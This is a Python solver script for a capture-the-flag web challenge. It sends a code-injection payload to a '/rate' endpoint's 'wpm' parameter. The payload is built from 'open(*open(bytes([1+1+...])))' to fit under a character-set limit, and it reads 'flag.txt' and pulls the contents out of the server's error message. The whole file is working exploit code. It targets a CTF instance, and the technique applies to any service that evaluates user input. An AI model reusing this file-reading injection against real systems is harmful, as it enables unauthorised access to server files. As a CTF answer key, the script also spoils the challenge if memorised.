#!/usr/bin/env python3
from __future__ import annotations

import re
import sys
import time

import requests

DEFAULT_BASE = "https://5d2b9f9c-9423-4fad-88f9-942e76d77544.challs.scriptsorcerers.xyz/"
FILENAMES = (b"flag.txt", b"/app/flag.txt")
FLAG_PATTERNS = (
    re.compile(r"[A-Za-z0-9_]+\{[^{}\r\n]+\}"),
    re.compile(r"No such file or directory: '([^'\r\n]+)'"),
)


def ones(value: int) -> str:
    return "+".join("1" for _ in range(value))


def build_payload(filename: bytes) -> str:
    parts = [f"bytes([{ones(byte)}])" for byte in filename]
    payload = f"open(*open({'+'.join(parts)}))"
    if len(set(payload)) > 18:
        raise ValueError(f"payload uses {len(set(payload))} distinct characters")
    return payload


def extract_flag(body: str) -> str | None:
    for pattern in FLAG_PATTERNS:
        match = pattern.search(body)
        if match:
            value = match.group(0 if pattern.groups == 0 else 1).strip()
            if "{" in value and "}" in value:
                return value
    return None


def solve(base_url: str) -> str:
    last_error = "no attempts made"
    for filename in FILENAMES:
        payload = build_payload(filename)
        response = requests.get(
            f"{base_url.rstrip('/')}/rate",
            params={"wpm": payload},
            timeout=10,
        )
        flag = extract_flag(response.text)
        if flag:
            return flag
        last_error = f"filename={filename!r} status={response.status_code} chars={len(set(payload))}"
    raise RuntimeError(f"flag not found ({last_error})")


def main() -> int:
    base_url = sys.argv[1] if len(sys.argv) > 1 else DEFAULT_BASE
    start = time.perf_counter()
    flag = solve(base_url)
    elapsed = time.perf_counter() - start
    print(flag)
    print(f"runtime={elapsed:.3f}s")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
